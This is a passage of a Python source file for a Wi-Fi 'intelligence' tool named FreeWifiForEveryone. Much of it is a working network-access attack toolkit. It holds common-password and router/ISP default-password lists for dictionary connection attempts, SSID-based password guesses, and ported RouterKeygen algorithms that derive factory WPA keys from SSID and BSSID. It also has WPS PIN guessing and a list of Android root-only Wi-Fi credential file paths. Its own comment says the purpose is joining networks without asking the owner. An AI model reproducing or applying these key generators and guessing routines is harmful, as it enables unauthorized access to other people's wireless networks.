#!/usr/bin/env python3
"""FreeWifiForEveryone (FWFE1) - cross-platform Wi-Fi intelligence dashboard.

Backends by platform
--------------------
Windows 10/11
    scan        WlanScan + WlanGetNetworkBssList (locale-independent)
    credentials WlanGetProfile + WLAN_PROFILE_GET_PLAINTEXT_KEY, XML parsed
                (UAC elevation required, requested automatically)
Android (Kivy APK)
    scan        WifiManager.getScanResults via pyjnius
    credentials tiered: root -> QR from screenshot
Android (Termux script)
    scan        termux-wifi-scaninfo -> cmd wifi (Shizuku) -> iwlist
Linux / macOS
    scan        nmcli / airport

The engine imports no Kivy symbols. All blocking work runs on a worker
thread and returns through Clock.schedule_once.

License: MIT
"""

from __future__ import annotations

import base64
import binascii
import ctypes
import hashlib
import json
import os
import platform
import re
import shutil
import subprocess
import sys
import tempfile
import threading
import time
import urllib.request
import webbrowser
import xml.etree.ElementTree as ET
import zipfile
from collections import deque
from typing import Any

# --------------------------------------------------------------------------
# Version & release metadata
# --------------------------------------------------------------------------
APP_VERSION = "1.8.0"
GITHUB_REPO = "Eli-Mira/FWFE1"
LATEST_RELEASE_API = "https://api.github.com/repos/%s/releases/latest" % GITHUB_REPO
RELEASES_URL = "https://github.com/%s/releases/latest" % GITHUB_REPO

# --------------------------------------------------------------------------
# Password suggestion engine data
# --------------------------------------------------------------------------
# Most common Wi-Fi passwords seen in the wild (for dictionary connect).
COMMON_PASSWORDS = [
    "password", "12345678", "123456789", "1234567890", "qwerty123",
    "password123", "admin1234", "letmein", "welcome1", "abc12345",
    "11111111", "00000000", "iloveyou", "adminadmin", "monkey123",
    "football", "princess", "dragon123", "qwertyuiop", "baseball",
    "123123123", "shadow123", "michael1", "soccer123", "jordan23",
    "password1", "qwerty", "asdfghjkl", "1q2w3e4r", "wifi12345",
    "helloworld", "internet", "wireless", "password!", "changeme",
    "default", "secret", "master123", "testtest", "guest1234",
]

# Router-brand default passwords, keyed by brand keyword found in the SSID
# or a known default-SSID prefix. Values are ordered by likelihood.
BRAND_DEFAULTS = {
    "tp-link": ["admin", "password", "12345678", "tplink1234"],
    "tplink": ["admin", "password", "12345678", "tplink1234"],
    "netgear": ["password", "netgear123", "secret", "12345678"],
    "linksys": ["admin", "password", "linksys123", "12345678"],
    "d-link": ["admin", "password", "dlink1234", "12345678"],
    "dlink": ["admin", "password", "dlink1234", "12345678"],
    "asus": ["admin", "password", "asus12345", "12345678"],
    "zoom": ["admin", "password", "zoom1234", "12345678"],
    "huawei": ["admin", "password", "huawei123", "12345678"],
    "zyxel": ["password", "zyxel1234", "12345678", "admin"],
    "billion": ["admin", "password", "billion123", "12345678"],
    "tenda": ["admin", "password", "tenda1234", "12345678"],
    "tp link": ["admin", "password", "12345678", "tplink1234"],
    "comtrend": ["admin", "password", "12345678", "comtrend123"],
    "belkin": ["password", "belkin123", "12345678", "admin"],
    "arris": ["password", "arris1234", "12345678", "admin"],
    "motorola": ["password", "motorola123", "12345678", "admin"],
    "cisco": ["admin", "password", "cisco1234", "12345678"],
    "ubiquiti": ["ubiquiti", "password", "12345678", "admin"],
    "grantrap": ["admin", "password", "12345678", "grantrap123"],
    # Common ISP / consumer gateway defaults (SSID keyword matched).
    "fritz": ["", "fritzbox", "12345678", "password"],
    "speedport": ["", "speedport", "12345678", "password"],
    "vodafone": ["", "vodafone", "12345678", "password"],
    "orange": ["", "orange", "12345678", "admin"],
    "livebox": ["", "admin", "12345678", "password"],
    "sfr": ["", "sfr", "12345678", "password"],
    "virgin": ["", "password", "12345678", "virgin123"],
    "sky": ["", "sky", "12345678", "password"],
    "talktalk": ["", "talktalk", "12345678", "password"],
    "bt": ["", "password", "12345678", "bt"],
    "plusnet": ["", "plusnet", "12345678", "password"],
    "xfinity": ["", "password", "12345678", "admin"],
    "comcast": ["", "password", "12345678", "admin"],
    "spectrum": ["", "password", "12345678", "admin"],
    "att": ["", "password", "12345678", "admin"],
    "verizon": ["", "password", "12345678", "admin"],
    "telstra": ["", "telstra", "12345678", "password"],
    "optus": ["", "optus", "12345678", "password"],
    "tpg": ["", "tpg", "12345678", "password"],
    "movistar": ["", "movistar", "12345678", "password"],
    "telekom": ["", "telekom", "12345678", "password"],
    "ee": ["", "ee", "12345678", "password"],
    "jio": ["", "jio", "12345678", "password"],
    "airtel": ["", "airtel", "12345678", "password"],
}

# SSID-derived Wi-Fi password suffixes and prefixes (human-chosen passphrases
# very often reuse the network name). Kept short so the generic common-password
# list still fits inside the default dictionary_connect attempt budget.
SSID_PASSWORD_SUFFIXES = ("", "123", "1234", "12345", "12345678", "1", "!",
                          "2024", "2025", "2026", "@123")

# --------------------------------------------------------------------------
# Router default-key generators (RouterKeygen-compatible, offline)
# --------------------------------------------------------------------------
# Algorithms ported from RouterKeygen (GPLv3, https://github.com/routerkeygen)
# and its algorithm references. They derive the factory WPA key from the
# broadcast SSID and/or BSSID, so a network can be joined without asking the
# owner for the password.

_BELKIN_ORDERS = (
    (6, 2, 3, 8, 5, 1, 7, 4),
    (1, 2, 3, 8, 5, 1, 7, 4),
    (1, 2, 3, 8, 5, 6, 7, 4),
    (6, 2, 3, 8, 5, 6, 7, 4),
)
_BELKIN_CHARSETS = ("024613578ACE9BDF", "944626378ace9bdf")

_DLINK_HASH = "XrqaHNpdSYw86215"

# OUI prefixes used by the RouterKeygen dispatch table.
_ARC_RADYAN_OUIS = (
    "0012BF", "001A2A", "001D19", "002308", "00264D", "507E5D", "1CC63C",
    "743170", "7C4FB5", "7E4FB5", "88252C", "849CA6", "880355",
)
_DLINK_OUIS = (
    "00055D", "000D88", "000F3D", "001195", "001346", "0015E9", "00179A",
    "00195B", "001B11", "001CF0", "001E58", "002191", "0022B0", "002401",
    "00265A", "14D64D", "1C7EE5", "28107B", "340804", "5CD998", "84C9B2",
    "9094E4", "ACF1DF", "B8A386", "BCF685", "C8BE19", "CCB255", "F07D68",
    "FC7516",
)
_BELKIN_OUIS = ("944452", "08863B", "EC1A59")
_HUAWEI_OUIS = (
    "001882", "001E10", "0022A1", "002568", "00259E", "0034FE", "00464B",
    "00664B", "00E0FC", "00F81C", "04021F", "04BD70", "04C06F", "04F938",
    "0819A6", "086361", "087A4C", "08E84F", "0C37DC", "0C96BF", "0CD6BD",
    "101B54", "104780", "105172", "10C61F", "14B968", "18C58A", "1C1D67",
    "1C8E5C", "2008ED", "200BC7", "202BC1", "20F3A3", "240995", "241FA0",
    "2469A5", "247F3C", "249EAB", "24DBAC", "283152", "283CE4", "285FDB",
    "286ED4", "2CCF58", "308730", "30D17E", "30F335", "3400A3", "346BD3",
    "34CDBE", "38F889", "3C4711", "3CDFBD", "3CF808", "404D8E", "40CBA8",
    "4455B1", "4846FB", "486276", "4C1FCC", "4C5499", "4C8BEF", "4CB16C",
    "509F27", "50A72B", "5439DF", "548998", "54A51B", "581F28", "582AF7",
    "587F66", "5C4CA9", "5C7D5E", "5CB395", "5CB43E", "5CF96A", "60DE44",
    "60E701", "6416F0", "643E8C", "64A651", "6889C1", "688F84", "68A0F6",
    "68A828", "7054F5", "70723C", "707BE8", "70A8E3", "74882A", "74A063",
    "781DBA", "786A89", "78D752", "78F5FD", "7C6097", "7CA23E", "8038BC",
    "80717A", "80B686", "80D09B", "80FB06", "AC4E91", "AC853D", "ACE215",
    "ACE87B", "CC53B5", "CC96A0", "CCA223", "CCCC81", "D440F0", "D46AA8",
    "D46E5C", "D494E8", "D4B110", "D4F9A1", "E0191D", "E0247F", "E03676",
    "E09796", "E435C8", "E468A3", "E4C2D1", "E8088B", "E8BDD1", "E8CD2D",
    "EC233D", "EC388F", "ECCB30", "F4559C", "F48E92", "F49FF3", "F4C714",
    "F4DCF9", "F4E3FB", "F80113", "F83DFF", "F84ABF", "F898B9", "F8BF09",
    "F8E811", "FC48EF", "FCE33C",
)

# Huawei mac2wepkey lookup tables.
_HW_A = (
    (0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0),
    (0, 1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15),
    (0, 13, 10, 7, 5, 8, 15, 2, 10, 7, 0, 13, 15, 2, 5, 8),
    (0, 1, 3, 2, 7, 6, 4, 5, 15, 14, 12, 13, 8, 9, 11, 10),
    (0, 5, 11, 14, 7, 2, 12, 9, 15, 10, 4, 1, 8, 13, 3, 6),
    (0, 4, 8, 12, 0, 4, 8, 12, 0, 4, 8, 12, 0, 4, 8, 12),
    (0, 1, 3, 2, 6, 7, 5, 4, 12, 13, 15, 14, 10, 11, 9, 8),
    (0, 8, 0, 8, 1, 9, 1, 9, 2, 10, 2, 10, 3, 11, 3, 11),
    (0, 5, 11, 14, 6, 3, 13, 8, 12, 9, 7, 2, 10, 15, 1, 4),
    (0, 9, 2, 11, 5, 12, 7, 14, 10, 3, 8, 1, 15, 6, 13, 4),
    (0, 14, 13, 3, 11, 5, 6, 8, 6, 8, 11, 5, 13, 3, 0, 14),
    (0, 12, 8, 4, 1, 13, 9, 5, 2, 14, 10, 6, 3, 15, 11, 7),
    (0, 4, 9, 13, 2, 6, 11, 15, 4, 0, 13, 9, 6, 2, 15, 11),
    (0, 8, 1, 9, 3, 11, 2, 10, 6, 14, 7, 15, 5, 13, 4, 12),
    (0, 1, 3, 2, 7, 6, 4, 5, 14, 15, 13, 12, 9, 8, 10, 11),
    (0, 1, 3, 2, 6, 7, 5, 4, 13, 12, 14, 15, 11, 10, 8, 9),
)
_HW_N = (
    (0, 14, 10, 4, 8, 6, 2, 12, 0, 14, 10, 4, 8, 6, 2, 12),
    (0, 8, 0, 8, 3, 11, 3, 11, 6, 14, 6, 14, 5, 13, 5, 13),
    (0, 0, 3, 3, 2, 2, 1, 1, 4, 4, 7, 7, 6, 6, 5, 5),
    (0, 11, 12, 7, 15, 4, 3, 8, 14, 5, 2, 9, 1, 10, 13, 6),
    (0, 5, 1, 4, 6, 3, 7, 2, 12, 9, 13, 8, 10, 15, 11, 14),
    (0, 14, 4, 10, 11, 5, 15, 1, 6, 8, 2, 12, 13, 3, 9, 7),
    (0, 9, 0, 9, 5, 12, 5, 12, 10, 3, 10, 3, 15, 6, 15, 6),
    (0, 5, 11, 14, 2, 7, 9, 12, 12, 9, 7, 2, 14, 11, 5, 0),
    (0, 0, 0, 0, 4, 4, 4, 4, 0, 0, 0, 0, 4, 4, 4, 4),
    (0, 8, 1, 9, 3, 11, 2, 10, 5, 13, 4, 12, 6, 14, 7, 15),
    (0, 14, 13, 3, 9, 7, 4, 10, 6, 8, 11, 5, 15, 1, 2, 12),
    (0, 13, 10, 7, 4, 9, 14, 3, 10, 7, 0, 13, 14, 3, 4, 9),
    (0, 1, 3, 2, 6, 7, 5, 4, 15, 14, 12, 13, 9, 8, 10, 11),
    (0, 1, 3, 2, 4, 5, 7, 6, 12, 13, 15, 14, 8, 9, 11, 10),
    (0, 6, 12, 10, 9, 15, 5, 3, 2, 4, 14, 8, 11, 13, 7, 1),
    (0, 11, 6, 13, 13, 6, 11, 0, 11, 0, 13, 6, 6, 13, 0, 11),
    (0, 12, 8, 4, 1, 13, 9, 5, 3, 15, 11, 7, 2, 14, 10, 6),
    (0, 12, 9, 5, 2, 14, 11, 7, 5, 9, 12, 0, 7, 11, 14, 2),
    (0, 6, 13, 11, 10, 12, 7, 1, 5, 3, 8, 14, 15, 9, 2, 4),
    (0, 9, 3, 10, 7, 14, 4, 13, 14, 7, 13, 4, 9, 0, 10, 3),
    (0, 4, 8, 12, 1, 5, 9, 13, 2, 6, 10, 14, 3, 7, 11, 15),
    (0, 1, 2, 3, 5, 4, 7, 6, 11, 10, 9, 8, 14, 15, 12, 13),
    (0, 7, 15, 8, 14, 9, 1, 6, 12, 11, 3, 4, 2, 5, 13, 10),
    (0, 5, 10, 15, 4, 1, 14, 11, 8, 13, 2, 7, 12, 9, 6, 3),
    (0, 11, 6, 13, 13, 6, 11, 0, 10, 1, 12, 7, 7, 12, 1, 10),
    (0, 13, 10, 7, 4, 9, 14, 3, 8, 5, 2, 15, 12, 1, 6, 11),
    (0, 4, 9, 13, 2, 6, 11, 15, 5, 1, 12, 8, 7, 3, 14, 10),
    (0, 14, 12, 2, 8, 6, 4, 10, 0, 14, 12, 2, 8, 6, 4, 10),
    (0, 0, 0, 0, 1, 1, 1, 1, 2, 2, 2, 2, 3, 3, 3, 3),
    (0, 15, 14, 1, 12, 3, 2, 13, 8, 7, 6, 9, 4, 11, 10, 5),
    (0, 10, 4, 14, 9, 3, 13, 7, 2, 8, 6, 12, 11, 1, 15, 5),
    (0, 10, 5, 15, 11, 1, 14, 4, 6, 12, 3, 9, 13, 7, 8, 2),
    (0, 4, 9, 13, 3, 7, 10, 14, 7, 3, 14, 10, 4, 0, 13, 9),
)
_HW_KEY_DIGITS = (30, 31, 32, 33, 34, 35, 36, 37, 38, 39, 61, 62, 63, 64, 65, 66)


def _clean_mac(bssid: str) -> str:
    """Return the 12 hex digits of a BSSID uppercase (no separators)."""
    return re.sub(r"[^0-9a-fA-F]", "", str(bssid or "")).upper()


def _increment_mac(mac: str, increment: int = 1) -> str:
    """RouterKeygen incrementMac: add to the hex value, pad, lowercase."""
    try:
        value = int(mac, 16) + increment
    except ValueError:
        return mac
    return format(value, "0%dX" % len(mac)).lower()[-len(mac):]


def _keygen_dlink(mac: str) -> list[str]:
    key = (
        mac[11] + mac[0] + mac[10] + mac[1] + mac[9] + mac[2] +
        mac[8] + mac[3] + mac[7] + mac[4] + mac[6] + mac[5] +
        mac[1] + mac[6] + mac[8] + mac[9] + mac[11] + mac[2] +
        mac[4] + mac[10]
    )
    out = []
    for ch in key:
        idx = int(ch, 16)
        out.append(_DLINK_HASH[idx])
    return ["".join(out)]


def _keygen_belkin(ssid: str, mac: str) -> list[str]:
    out: list[str] = []

    def gen(mac8: str, charset: str, order: tuple[int, ...]) -> None:
        if len(mac8) != 8:
            return
        try:
            key = "".join(charset[int(mac8[order[i] - 1], 16)] for i in range(8))
        except (ValueError, IndexError):
            return
        if key not in out:
            out.append(key)

    if len(mac) != 12:
        return out
    if ssid.startswith("B"):
        gen(mac[4:], _BELKIN_CHARSETS[0], _BELKIN_ORDERS[0])
    elif ssid.startswith("b"):
        inc = _increment_mac(mac, 1)
        gen(inc[4:], _BELKIN_CHARSETS[1], _BELKIN_ORDERS[0])
        if not inc.startswith("944452"):
            gen(inc[4:], _BELKIN_CHARSETS[1], _BELKIN_ORDERS[2])
            inc = _increment_mac(inc, 1)
            gen(inc[4:], _BELKIN_CHARSETS[1], _BELKIN_ORDERS[0])
    else:
        cur = mac
        for _ in range(3):
            for order in _BELKIN_ORDERS:
                gen(cur[4:], _BELKIN_CHARSETS[0], order)
                gen(cur[4:], _BELKIN_CHARSETS[1], order)
            cur = _increment_mac(cur, 1)
    return out


def _keygen_zyxel(ssid: str, mac: str) -> list[str]:
    if len(mac) != 12:
        return []
    mod = (mac[:8] + ssid[-4:]).lower().encode("ascii", "ignore")
    return [hashlib.md5(mod).hexdigest()[:20].upper()]


def _keygen_arcadyan(mac: str) -> list[str]:
    if len(mac) != 12:
        return []
    try:
        c1 = str(int(mac[8:], 16))
    except ValueError:
        return []
    while len(c1) < 5:
        c1 = "0" + c1
    s7, s8, s9, s10 = c1[1], c1[2], c1[3], c1[4]
    m9, m10, m11, m12 = mac[8], mac[9], mac[10], mac[11]
    tmp_k1 = format(int(s7, 16) + int(s8, 16) + int(m11, 16) + int(m12, 16), "x")
    tmp_k2 = format(int(m9, 16) + int(m10, 16) + int(s9, 16) + int(s10, 16), "x")
    k1 = int(tmp_k1[-1], 16)
    k2 = int(tmp_k2[-1], 16)
    x1 = format(k1 ^ int(s10, 16), "x")
    x2 = format(k1 ^ int(s9, 16), "x")
    x3 = format(k1 ^ int(s8, 16), "x")
    y1 = format(k2 ^ int(m10, 16), "x")
    y2 = format(k2 ^ int(m11, 16), "x")
    y3 = format(k2 ^ int(m12, 16), "x")
    z1 = format(int(m11, 16) ^ int(s10, 16), "x")
    z2 = format(int(m12, 16) ^ int(s9, 16), "x")
    z3 = format(k1 ^ k2, "x")
    wpa = (x1 + y1 + z1 + x2 + y2 + z2 + x3 + y3 + z3).upper()
    keys = [wpa]
    if "0" in wpa:
        keys.append(wpa.replace("0", "1"))
    return keys


def _keygen_wlan6(ssid: str, mac: str) -> list[str]:
    if len(mac) != 12:
        return []
    try:
        sub = [int(ch, 16) for ch in ssid[-6:]]
    except ValueError:
        return []
    last = [int(mac[10], 16), int(mac[11], 16)]
    keys: list[str] = []
    for i in range(10):
        aux = i + sub[3] + last[0] + last[1]
        aux1 = sub[1] + sub[2] + sub[4] + sub[5]
        second = aux ^ sub[5]
        sixth = aux ^ sub[4]
        tenth = aux ^ sub[3]
        third = aux1 ^ sub[2]
        seventh = aux1 ^ last[0]
        eleventh = aux1 ^ last[1]
        fourth = last[0] ^ sub[5]
        eighth = last[1] ^ sub[4]
        twelfth = aux ^ aux1
        fifth = second ^ eighth
        ninth = seventh ^ eleventh
        thirteenth = third ^ tenth
        first = twelfth ^ sixth
        key = "".join("%X" % (v & 0xF) for v in (
            first, second, third, fourth, fifth, sixth, seventh,
            eighth, ninth, tenth, eleventh, twelfth, thirteenth,
        ))
        if key not in keys:
            keys.append(key)
    return keys


def _keygen_huawei(ssid: str, mac: str) -> list[str]:
    if len(mac) != 12:
        return []
    try:
        m = [int(ch, 16) for ch in mac]
        a, n = _HW_A, _HW_N
        s1 = (n[1][m[0]] ^ a[4][m[1]] ^ a[6][m[2]] ^ a[1][m[3]]
              ^ a[11][m[4]] ^ n[20][m[5]] ^ a[10][m[6]] ^ a[4][m[7]]
              ^ a[8][m[8]] ^ a[2][m[9]] ^ a[5][m[10]] ^ a[9][m[11]] ^ 5)
        s2 = (n[2][m[0]] ^ n[8][m[1]] ^ n[15][m[2]] ^ n[17][m[3]]
              ^ a[12][m[4]] ^ n[21][m[5]] ^ n[24][m[6]] ^ a[9][m[7]]
              ^ n[27][m[8]] ^ n[29][m[9]] ^ a[11][m[10]] ^ n[32][m[11]] ^ 10)
        s3 = (n[3][m[0]] ^ n[9][m[1]] ^ a[5][m[2]] ^ a[9][m[3]]
              ^ n[19][m[4]] ^ n[22][m[5]] ^ a[12][m[6]] ^ n[25][m[7]]
              ^ a[11][m[8]] ^ a[13][m[9]] ^ n[30][m[10]] ^ n[33][m[11]] ^ 11)
        s4 = (n[4][m[0]] ^ n[10][m[1]] ^ n[16][m[2]] ^ n[18][m[3]]
              ^ a[13][m[4]] ^ n[23][m[5]] ^ a[1][m[6]] ^ n[26][m[7]]
              ^ n[28][m[8]] ^ a[3][m[9]] ^ a[6][m[10]] ^ a[0][m[11]] ^ 10)
        ya = (a[2][m[0]] ^ n[11][m[1]] ^ a[7][m[2]] ^ a[8][m[3]]
              ^ a[14][m[4]] ^ a[5][m[5]] ^ a[5][m[6]] ^ a[2][m[7]]
              ^ a[0][m[8]] ^ a[1][m[9]] ^ a[15][m[10]] ^ a[0][m[11]] ^ 13)
        yb = (n[5][m[0]] ^ n[12][m[1]] ^ a[5][m[2]] ^ a[7][m[3]]
              ^ a[2][m[4]] ^ a[14][m[5]] ^ a[1][m[6]] ^ a[5][m[7]]
              ^ a[0][m[8]] ^ a[0][m[9]] ^ n[31][m[10]] ^ a[15][m[11]] ^ 4)
        yc = (a[3][m[0]] ^ a[5][m[1]] ^ a[2][m[2]] ^ a[10][m[3]]
              ^ a[7][m[4]] ^ a[8][m[5]] ^ a[14][m[6]] ^ a[5][m[7]]
              ^ a[5][m[8]] ^ a[2][m[9]] ^ a[0][m[10]] ^ a[1][m[11]] ^ 7)
        yd = (n[6][m[0]] ^ n[13][m[1]] ^ a[8][m[2]] ^ a[2][m[3]]
              ^ a[5][m[4]] ^ a[7][m[5]] ^ a[2][m[6]] ^ a[14][m[7]]
              ^ a[1][m[8]] ^ a[5][m[9]] ^ a[0][m[10]] ^ a[0][m[11]] ^ 14)
        ye = (n[7][m[0]] ^ n[14][m[1]] ^ a[3][m[2]] ^ a[5][m[3]]
              ^ a[2][m[4]] ^ a[10][m[5]] ^ a[7][m[6]] ^ a[8][m[7]]
              ^ a[14][m[8]] ^ a[5][m[9]] ^ a[5][m[10]] ^ a[2][m[11]] ^ 7)
        idx = (ya, yb, yc, yd, ye)
        return ["".join(str(_HW_KEY_DIGITS[i]) for i in idx)]
    except (IndexError, ValueError):
        return []


def _keygen_hg824x(mac: str) -> list[str]:
    if len(mac) != 12:
        return []
    try:
        wpa = mac[6:8]
        last_pair = int(mac[10:], 16)
        if last_pair <= 8:
            fifth_pair = (int(mac[8:10], 16) - 1) & 0xFF
            wpa += format(fifth_pair, "x")
        else:
            wpa += mac[8:10]
        last_char = int(mac[11], 16)
        if last_char <= 8:
            next_part = (int(mac[10], 16) - 1) & 0xF
            wpa += format(next_part, "x")
        else:
            wpa += mac[10]
        table = {8: "F", 9: "0", 10: "1", 11: "2", 12: "3", 13: "4",
                 14: "5", 15: "6", 0: "7", 1: "8", 2: "9", 3: "A",
                 4: "B", 5: "C", 6: "D", 7: "E"}
        wpa += table[last_char]
        prefix_map = {"28": "03", "08": "05", "80": "06", "E0": "0C",
                      "00": "0D", "10": "0E", "CC": "12", "D4": "35",
                      "AC": "1A", "20": "1F", "70": "20", "F8": "21",
                      "48": "24"}
        suffix = prefix_map.get(mac[:2])
        if not suffix:
            return []
        return [(wpa + suffix).upper()]
    except (ValueError, KeyError):
        return []


def generate_router_keys(ssid: str, bssid: str = "") -> list[str]:
    """Generate factory-default WPA keys from SSID/BSSID (RouterKeygen style)."""
    ssid = str(ssid or "")
    mac = _clean_mac(bssid)
    if not ssid or ssid == "<hidden>":
        return []
    keys: list[str] = []

    def add(values: list[str]) -> None:
        for value in values:
            if value and value not in keys:
                keys.append(value)

    oui = mac[:6]
    if mac and (oui == "F8D111" or "tp-link" in ssid.lower()
                or "tplink" in ssid.lower()):
        if len(mac) == 12:
            add([mac[4:]])
    if mac and (re.match(r"^(DL|dl)ink-[0-9a-fA-F]{6}$", ssid)
                or oui in _DLINK_OUIS):
        if len(mac) == 12:
            add(_keygen_dlink(mac))
    if mac and (re.match(r"^(B|b)elkin(\.|_)[0-9a-fA-F]{3,6}$", ssid)
                or oui in _BELKIN_OUIS):
        add(_keygen_belkin(ssid, mac))
    if mac and re.match(r"^(WLAN|JAZZTEL)_[0-9a-fA-F]{4}$", ssid):
        add(_keygen_zyxel(ssid, mac))
    if re.match(r"^Discus--?[0-9a-fA-F]{6}$", ssid):
        try:
            result = (int(ssid[-6:], 16) - 0xD0EC31) >> 2
            add(["YW0" + str(result)])
        except ValueError:
            pass
    if re.match(r"^TECOM-AH4(021|222)-[0-9a-zA-Z]{6}$", ssid):
        add([hashlib.sha1(ssid.encode("utf-8")).hexdigest()[:26]])
    if mac and re.match(r"^(WLAN|WiFi|YaCom)[0-9a-zA-Z]{6}$", ssid):
        add(_keygen_wlan6(ssid, mac))
    if mac and (re.match(r"^(Arcor|EasyBox|Vodafone|WLAN)(-| )[0-9a-fA-F]{6}$", ssid)
                or re.match(r"^Vodafone[0-9a-zA-Z]{4}$", ssid)
                or oui in _ARC_RADYAN_OUIS):
        add(_keygen_arcadyan(mac))
    if mac and re.match(r"^wifimedia_R-[0-9a-zA-Z]{4}$", ssid) and len(mac) == 12:
        base = mac[:11].lower() + "0"
        add([base, base.upper()])
    if re.match(r"^(OTE[0-9a-fA-F]{6}|conn-x[0-9a-fA-F]{6})$", ssid) or ssid == "CONN-X":
        if len(mac) == 12:
            add([mac.lower()])
        add(["1234567890123"])
    if re.match(r"^OTE[0-9a-fA-F]{6}$", ssid) and len(mac) != 12:
        tail = ssid[-4:]
        add(["c87b5b" + tail, "fcc897" + tail, "681ab2" + tail,
             "b075d5" + tail, "384608" + tail])
    if re.match(r"^OTE[0-9a-fA-F]{4}$", ssid) and mac.startswith("001333"):
        if len(mac) == 12:
            add(["0" + mac.lower()])
    if re.match(r"^Megared[0-9a-fA-F]{4}$", ssid):
        if len(mac) == 12 and ssid[-4:].lower() == mac[-4:].lower():
            add([mac[2:]])
    if mac and (re.match(r"^INFINITUM[0-9a-zA-Z]{4}$", ssid)
                or oui in _HUAWEI_OUIS):
        add(_keygen_huawei(ssid, mac))
    if mac and oui in _HUAWEI_OUIS and len(mac) == 12:
        add(_keygen_hg824x(mac))
    return keys


def suggest_ssid_passwords(ssid: str) -> list[str]:
    """SSID-derived password guesses, most plausible first."""
    ssid = str(ssid or "").strip()
    if not ssid or ssid == "<hidden>":
        return []
    compact = re.sub(r"\s+", "", ssid)
    bases: list[str] = []
    for b in (ssid, compact, ssid.lower(), compact.lower()):
        if b and b not in bases:
            bases.append(b)
    out: list[str] = []

    def add(value: str) -> None:
        if value and value not in out:
            out.append(value)

    # Core reuse of the network name first.
    for b in bases:
        add(b)
    for b in bases[:2]:
        add(b + "123")
        add(b + "1234")
        add(b + "12345678")
    # Remaining suffix combinations.
    for b in bases:
        for suffix in SSID_PASSWORD_SUFFIXES:
            add(b + suffix)
    return out


def _wps_pin_checksum(first7: str) -> str:
    """Return the WPS 8th checksum digit for a 7-digit PIN prefix."""
    digits = [int(c) for c in str(first7).strip() if c.isdigit()]
    if len(digits) != 7:
        raise ValueError("WPS PIN prefix must be exactly 7 digits")
    total = 3 * sum(digits[0::2]) + sum(digits[1::2])
    return str((10 - (total % 10)) % 10)


def _wps_default_pins(ssid: str = "", bssid: str = "") -> list[str]:
    """Small list of common WPS PINs to try blindly.

    Includes the classic factory default (12345670) plus PINs implied by
    the BSSID when a vendor embeds it (Digicert-style calculator used by
    several ISP routers). The checksum digit is always normalised.
    """
    pins: list[str] = []

    def add(prefix7: str) -> None:
        if len(prefix7) == 7 and prefix7.isdigit():
            try:
                pin = prefix7 + _wps_pin_checksum(prefix7)
            except ValueError:
                return
            if pin not in pins:
                pins.append(pin)

    add("1234567")
    add("0000000")
    mac = _clean_mac(bssid)
    if len(mac) == 12:
        # Some vendors derive the PIN bytes from the last 3 octets.
        try:
            add("%07d" % (int(mac[-6:], 16) % 10000000))
            add("%07d" % (int(mac[:6], 16) % 10000000))
        except ValueError:
            pass
    return pins

# --------------------------------------------------------------------------
# Platform detection
# --------------------------------------------------------------------------
IS_WINDOWS = platform.system() == "Windows"
IS_MACOS = platform.system() == "Darwin"
IS_TERMUX = "com.termux" in os.environ.get("PREFIX", "")
IS_ANDROID = IS_TERMUX or "ANDROID_ROOT" in os.environ
IS_LINUX = platform.system() == "Linux" and not IS_ANDROID

SCAN_TIMEOUT = 30
CRED_TIMEOUT = 20
UPDATE_TIMEOUT = 20
ANDROID_SCAN_WINDOW = 120  # seconds
ANDROID_SCAN_QUOTA = 4     # foreground scans allowed per window

ROOT_BINARIES = ("tsu", "su", "sudo")
ANDROID_CRED_FILES = (
    "/data/misc/apexdata/com.android.wifi/WifiConfigStore.xml",
    "/data/misc/wifi/WifiConfigStore.xml",
    "/data/misc/wifi/wpa_supplicant.conf",
)
SCREENSHOT_DIRS = (
    "/sdcard/Pictures/Screenshots",
    "/sdcard/DCIM/Screenshots",
    "/storage/emulated/0/Pictures/Screenshots",
    "/storage/emulated/0/DCIM/Screenshots",
)

CREATE_NO_WINDOW = 0x08000000 if IS_WINDOWS else 0
DETACHED_PROCESS = 0x00000008 if IS_WINDOWS else 0


def _parse_version(tag: str) -> tuple[int, ...]:
    nums = [int(n) for n in re.findall(r"\d+", str(tag or ""))]
    return tuple(nums) if nums else (0,)


def _is_newer_version(latest: str, current: str = APP_VERSION) -> bool:
    a = list(_parse_version(latest))
    b = list(_parse_version(current))
    width = max(len(a), len(b))
    a.extend([0] * (width - len(a)))
    b.extend([0] * (width - len(b)))
    return tuple(a) > tuple(b)


class EngineError(RuntimeError):
    """Recoverable hardware or tooling failure."""


class PrivilegeRequired(EngineError):
    """An operation needs elevation (UAC) or root."""


def _pick(mapping: dict[str, Any], *names: str, default: Any = "") -> Any:
    """First present, non-empty key. Tolerates key-case drift between APIs."""
    for name in names:
        value = mapping.get(name)
        if value not in (None, ""):
            return value
    return default


# --------------------------------------------------------------------------
# Windows WlanAPI bindings
# --------------------------------------------------------------------------
class _GUID(ctypes.Structure):
    _fields_ = [("Data", ctypes.c_ubyte * 16)]


class _DOT11_SSID(ctypes.Structure):
    _fields_ = [("uSSIDLength", ctypes.c_ulong), ("ucSSID", ctypes.c_ubyte * 32)]


class _WLAN_INTERFACE_INFO(ctypes.Structure):
    _fields_ = [
        ("InterfaceGuid", _GUID),
        ("strInterfaceDescription", ctypes.c_wchar * 256),
        ("isState", ctypes.c_uint),
    ]


class _WLAN_INTERFACE_INFO_LIST(ctypes.Structure):
    _fields_ = [
        ("dwNumberOfItems", ctypes.c_ulong),
        ("dwIndex", ctypes.c_ulong),
        ("InterfaceInfo", _WLAN_INTERFACE_INFO * 1),
    ]


class _WLAN_PROFILE_INFO(ctypes.Structure):
    _fields_ = [
        ("strProfileName", ctypes.c_wchar * 256),
        ("dwFlags", ctypes.c_ulong),
    ]


class _WLAN_PROFILE_INFO_LIST(ctypes.Structure):
    _fields_ = [
        ("dwNumberOfItems", ctypes.c_ulong),
        ("dwIndex", ctypes.c_ulong),
        ("ProfileInfo", _WLAN_PROFILE_INFO * 1),
    ]


class _WLAN_RATE_SET(ctypes.Structure):
    _fields_ = [("uRateSetLength", ctypes.c_ulong),
                ("usRateSet", ctypes.c_ushort * 126)]


class _WLAN_BSS_ENTRY(ctypes.Structure):
    _fields_ = [
        ("dot11Ssid", _DOT11_SSID),
        ("uPhyId", ctypes.c_ulong),
        ("dot11Bssid", ctypes.c_ubyte * 6),
        ("dot11BssType", ctypes.c_uint),
        ("dot11BssPhyType", ctypes.c_uint),
        ("lRssi", ctypes.c_long),
        ("uLinkQuality", ctypes.c_ulong),
